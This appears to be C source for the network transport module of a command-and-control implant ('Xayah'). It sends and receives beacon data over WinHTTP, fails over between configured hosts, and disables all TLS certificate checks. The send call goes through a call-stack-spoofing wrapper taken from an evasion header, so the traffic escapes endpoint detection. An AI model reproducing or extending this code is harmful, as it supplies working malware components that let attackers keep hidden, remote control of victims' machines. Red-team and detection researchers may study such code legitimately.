/*
 * Transport.c: HTTP/HTTPS transport via WinHTTP (PIC)
 */
#include <Xayah.h>
#include <Transport.h>
#include <Evasion.h>
#include <Memory.h>
#include <Debug.h>

/* SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS is not always available */
#ifndef SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS
#define SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS 0x3300
#endif

XAYAH BOOL HttpSend(
    PHOST_DATA  Host,
    PXBUFFER    Request,
    PXBUFFER    Response
) {
    NAMESPACE_XAYAH

    HINTERNET hSession = NULL;
    HINTERNET hConnect = NULL;
    HINTERNET hRequest = NULL;
    BOOL      bResult  = FALSE;
    DWORD     dwFlags  = 0;
    DWORD     dwRead   = 0;

    if ( !Host || !Request || !Response ) return FALSE;

    /* WinHTTP session */
    hSession = Instance->Win32.WinHttpOpen(
        Instance->Config.UserAgent,
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0
    );
    if ( !hSession ) goto CLEANUP;

    /* Connection */
    hConnect = Instance->Win32.WinHttpConnect(
        hSession,
        Host->Host,
        (INTERNET_PORT)Host->Port,
        0
    );
    if ( !hConnect ) goto CLEANUP;

    if ( Host->Secure )
        dwFlags |= WINHTTP_FLAG_SECURE;

    /* POST request */
    hRequest = Instance->Win32.WinHttpOpenRequest(
        hConnect,
        Instance->Config.Method,
        Instance->Config.Uris[ 0 ],
        NULL,
        WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        dwFlags
    );
    if ( !hRequest ) goto CLEANUP;

    /* Additional headers */
    if ( Instance->Config.Headers && Instance->Config.Headers[ 0 ] ) {
        Instance->Win32.WinHttpAddRequestHeaders(
            hRequest,
            Instance->Config.Headers[ 0 ],
            (DWORD)-1L,
            WINHTTP_ADDREQ_FLAG_ADD
        );
    }

    /* Ignore certificate errors in HTTPS mode (debug/lab) */
    if ( Host->Secure ) {
        DWORD dwOpt = SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS;
        Instance->Win32.WinHttpSetOption(
            hRequest,
            WINHTTP_OPTION_SECURITY_FLAGS,
            &dwOpt,
            sizeof(DWORD)
        );
    }

    XDBG( "HttpSend: WinHttpSendRequest..." );

    /* Send (spoofed call stack) */
    bResult = SpoofWinHttpSendRequest(
        hRequest,
        WINHTTP_NO_ADDITIONAL_HEADERS, 0,
        Request->Buffer,
        Request->Length,
        Request->Length,
        0
    );
    if ( !bResult ) {
        XDBG( "HttpSend: SendRequest FAILED" );
        goto CLEANUP;
    }

    XDBG( "HttpSend: ReceiveResponse..." );
    bResult = Instance->Win32.WinHttpReceiveResponse( hRequest, NULL );
    if ( !bResult ) {
        XDBG( "HttpSend: ReceiveResponse FAILED" );
        goto CLEANUP;
    }

    /* Read response in chunks */
    Response->Buffer = NULL;
    Response->Length = 0;
    bResult = FALSE;

    do {
        DWORD dwAvail = 0;
        PVOID pChunk  = NULL;

        Instance->Win32.WinHttpQueryDataAvailable( hRequest, &dwAvail );
        if ( dwAvail == 0 ) break;

        if ( Response->Buffer )
            pChunk = NtHeapReAlloc( Response->Buffer, Response->Length + dwAvail );
        else
            pChunk = NtHeapAlloc( dwAvail );

        if ( !pChunk ) goto CLEANUP;
        Response->Buffer = pChunk;

        Instance->Win32.WinHttpReadData(
            hRequest,
            (PBYTE)Response->Buffer + Response->Length,
            dwAvail,
            &dwRead
        );
        Response->Length += dwRead;
    } while ( TRUE );

    bResult = ( Response->Length > 0 );

CLEANUP:
    if ( hRequest ) Instance->Win32.WinHttpCloseHandle( hRequest );
    if ( hConnect ) Instance->Win32.WinHttpCloseHandle( hConnect );
    if ( hSession ) Instance->Win32.WinHttpCloseHandle( hSession );
    return bResult;
}

XAYAH VOID HostFailed( PHOST_DATA *Hosts )
{
    NAMESPACE_XAYAH
    if ( !Hosts || !(*Hosts) ) return;
    (*Hosts)->Failed++;
    if ( (*Hosts)->Next )
        *Hosts = (*Hosts)->Next;
    else
        *Hosts = Instance->Config.Hosts;
}
